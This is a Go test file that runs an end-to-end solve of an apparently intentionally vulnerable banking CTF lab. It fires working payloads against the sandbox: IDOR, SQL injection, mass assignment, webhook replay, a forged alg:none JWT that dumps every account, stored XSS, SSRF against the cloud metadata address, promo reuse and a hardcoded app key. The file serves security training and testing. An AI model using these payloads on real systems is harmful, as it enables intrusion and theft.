package server_test

import (
	"bytes"
	"crypto/hmac"
	"crypto/sha512"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/theGoodB0rg/leakyledger/internal/analytics"
	"github.com/theGoodB0rg/leakyledger/internal/game"
	"github.com/theGoodB0rg/leakyledger/internal/geo"
	"github.com/theGoodB0rg/leakyledger/internal/server"
	"github.com/theGoodB0rg/leakyledger/internal/store"
)

const (
	webhookSecret = "ws"
	gameSecret    = "gsecret"
	appKey        = "ll_test_key"
)

func newServer(t *testing.T) *httptest.Server {
	t.Helper()
	st, err := store.Open(":memory:")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { st.Close() })
	an, _ := analytics.Open(":memory:")
	t.Cleanup(func() { an.Close() })
	gm := game.New(st, gameSecret)
	srv, err := server.New(st, gm, an, server.Config{
		JWTSecret: "js", WebhookSecret: webhookSecret, GameSecret: gameSecret, AppKey: appKey, Geo: geo.Open(""),
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv.Handler())
	t.Cleanup(ts.Close)
	return ts
}

func do(t *testing.T, method, url, token string, body any) (int, map[string]any) {
	t.Helper()
	return doH(t, method, url, token, body, nil)
}

// doH is do with extra request headers.
func doH(t *testing.T, method, url, token string, body any, hdr map[string]string) (int, map[string]any) {
	t.Helper()
	var r io.Reader
	if body != nil {
		b, _ := json.Marshal(body)
		r = bytes.NewReader(b)
	}
	req, _ := http.NewRequest(method, url, r)
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	for k, v := range hdr {
		req.Header.Set(k, v)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	var m map[string]any
	_ = json.NewDecoder(resp.Body).Decode(&m)
	return resp.StatusCode, m
}

func b64(s string) string { return base64.RawURLEncoding.EncodeToString([]byte(s)) }

// TestCTFFlow runs the whole end-to-end CTF: get a sandbox, solve every
// challenge, and confirm the scoreboard credits each one.
func TestCTFFlow(t *testing.T) {
	ts := newServer(t)

	// 1. mint a sandbox
	status, m := do(t, "POST", ts.URL+"/api/new", "", nil)
	if status != 201 {
		t.Fatalf("new sandbox: %d %v", status, m)
	}
	tenant := m["tenant"].(string)
	base := ts.URL + "/t/" + tenant

	// 2. log in as the demo user
	_, m = do(t, "POST", base+"/api/login", "", map[string]string{"email": "you@leakyledger.lab", "password": "password"})
	token, _ := m["token"].(string)
	if token == "" {
		t.Fatal("login returned no token")
	}

	// 3. IDOR — read a transaction belonging to the seeded victim (your own
	// opening-credit txn id, minus one, is the victim's).
	_, m = do(t, "GET", base+"/api/transactions", token, nil)
	txns := m["transactions"].([]any)
	yourTxnID := int64(txns[0].(map[string]any)["ID"].(float64))
	status, m = do(t, "GET", fmt.Sprintf("%s/api/transactions/%d", base, yourTxnID-1), token, nil)
	if status != 200 {
		t.Fatalf("IDOR read failed: %d %v", status, m)
	}
	if int64(m["UserID"].(float64)) == 0 {
		t.Fatal("expected a victim transaction")
	}

	// 4. SQL injection — a quote breaks the search.
	status, m = do(t, "GET", base+"/api/search?ref=%27", token, nil)
	if status != 500 {
		t.Fatalf("SQLi should 500, got %d %v", status, m)
	}

	// 5. Mass assignment — register an admin with a fat balance.
	status, m = do(t, "POST", base+"/api/register", "", map[string]any{"email": "attacker@x.lab", "password": "p", "is_admin": true, "balance_kobo": 9999900})
	if status != 201 || m["is_admin"] != true {
		t.Fatalf("mass-assign failed: %d %v", status, m)
	}

	// 6. Double credit — deliver the same signed webhook twice.
	body := `{"event":"charge.success","data":{"reference":"REF-dup","amount":100000,"account":"you@leakyledger.lab","status":"success"}}`
	mac := hmac.New(sha512.New, []byte(webhookSecret))
	mac.Write([]byte(body))
	sig := hex.EncodeToString(mac.Sum(nil))
	for i := 0; i < 2; i++ {
		req, _ := http.NewRequest("POST", base+"/webhook", strings.NewReader(body))
		req.Header.Set("X-Signature", sig)
		resp, _ := http.DefaultClient.Do(req)
		resp.Body.Close()
	}

	// 7. JWT alg:none — forge an admin token and dump every account.
	forged := b64(`{"alg":"none","typ":"JWT"}`) + "." +
		b64(fmt.Sprintf(`{"sub":1,"admin":true,"tenant":"%s","exp":9999999999}`, tenant)) + "."
	status, m = do(t, "GET", base+"/api/admin/users", forged, nil)
	if status != 200 {
		t.Fatalf("admin dump via alg:none failed: %d %v", status, m)
	}
	// find the flag anywhere in the dumped secrets
	var flag string
	for _, u := range m["users"].([]any) {
		if s, _ := u.(map[string]any)["Secret"].(string); strings.HasPrefix(s, "FLAG{") {
			flag = s
		}
	}
	if !strings.HasPrefix(flag, "FLAG{") {
		t.Fatalf("admin flag not found, got %q", flag)
	}

	// 8. submit the captured flag
	status, m = do(t, "POST", base+"/api/game/flag", "", map[string]string{"challenge": "admin-flag", "flag": flag})
	if status != 200 || m["solved"] != true {
		t.Fatalf("flag submit failed: %d %v", status, m)
	}

	// 8b. stored XSS — post a payload to support.
	do(t, "POST", base+"/api/support", token, map[string]string{"body": "<img src=x onerror=alert(1)>"})
	// 8c. SSRF — point the avatar at an internal address.
	do(t, "POST", base+"/api/profile", token, map[string]any{"display_name": "me", "avatar": "http://169.254.169.254/latest/"})
	// 8d. promo reuse — redeem the one-time code twice.
	do(t, "POST", base+"/api/promo", token, map[string]string{"code": "WELCOME50"})
	do(t, "POST", base+"/api/promo", token, map[string]string{"code": "WELCOME50"})

	// 8e. mobile: the key baked into the APK opens the partner endpoint.
	if code, _ := doH(t, "GET", base+"/api/partner/config", "", nil, map[string]string{"X-App-Key": "wrong"}); code != http.StatusUnauthorized {
		t.Fatalf("partner config with a wrong key: want 401, got %d", code)
	}
	code, pm := doH(t, "GET", base+"/api/partner/config", "", nil, map[string]string{"X-App-Key": appKey})
	apkFlag, _ := pm["flag"].(string)
	if code != http.StatusOK || !strings.HasPrefix(apkFlag, "FLAG{") {
		t.Fatalf("partner config: want 200 + flag, got %d %v", code, pm)
	}
	if _, fm := do(t, "POST", base+"/api/game/flag", "", map[string]string{"challenge": "apk-secret", "flag": apkFlag}); fm["solved"] != true {
		t.Fatalf("apk-secret flag rejected: %v", fm)
	}
	// 8f. mobile: a transfer the app fired from its exported deep link.
	if code, sm := doH(t, "POST", base+"/api/send", token, map[string]any{"to_email": "victim@leakyledger.lab", "amount_kobo": 100},
		map[string]string{"X-LL-Origin": "deeplink"}); code != http.StatusOK {
		t.Fatalf("deeplink send: want 200, got %d %v", code, sm)
	}

	// 9. the scoreboard should now show every challenge solved.
	_, m = do(t, "GET", base+"/api/game/challenges", "", nil)
	prog := m["progress"].(map[string]any)
	solved := int(prog["solved"].(float64))
	total := int(prog["total"].(float64))
	if solved != total {
		t.Fatalf("expected all %d challenges solved, got %d", total, solved)
	}
	if int(prog["score"].(float64)) != int(prog["max_score"].(float64)) {
		t.Fatalf("expected full score, got %v/%v", prog["score"], prog["max_score"])
	}

	// 10. leaderboard includes us.
	_, m = do(t, "GET", base+"/api/game/leaderboard", "", nil)
	rows := m["leaderboard"].([]any)
	if len(rows) == 0 || rows[0].(map[string]any)["you"] != true {
		t.Fatalf("leaderboard should rank us first, got %v", rows)
	}
}

// A different tenant must not inherit our solves (isolation).
func TestSandboxIsolation(t *testing.T) {
	ts := newServer(t)
	_, m := do(t, "POST", ts.URL+"/api/new", "", nil)
	a := m["tenant"].(string)
	// solve something in A (SQLi)
	_, m = do(t, "POST", ts.URL+"/t/"+a+"/api/login", "", map[string]string{"email": "you@leakyledger.lab", "password": "password"})
	tok := m["token"].(string)
	do(t, "GET", ts.URL+"/t/"+a+"/api/search?ref=%27", tok, nil)

	_, m = do(t, "POST", ts.URL+"/api/new", "", nil)
	b := m["tenant"].(string)
	_, m = do(t, "GET", ts.URL+"/t/"+b+"/api/game/challenges", "", nil)
	if int(m["progress"].(map[string]any)["solved"].(float64)) != 0 {
		t.Fatal("tenant B inherited solves from A")
	}
}
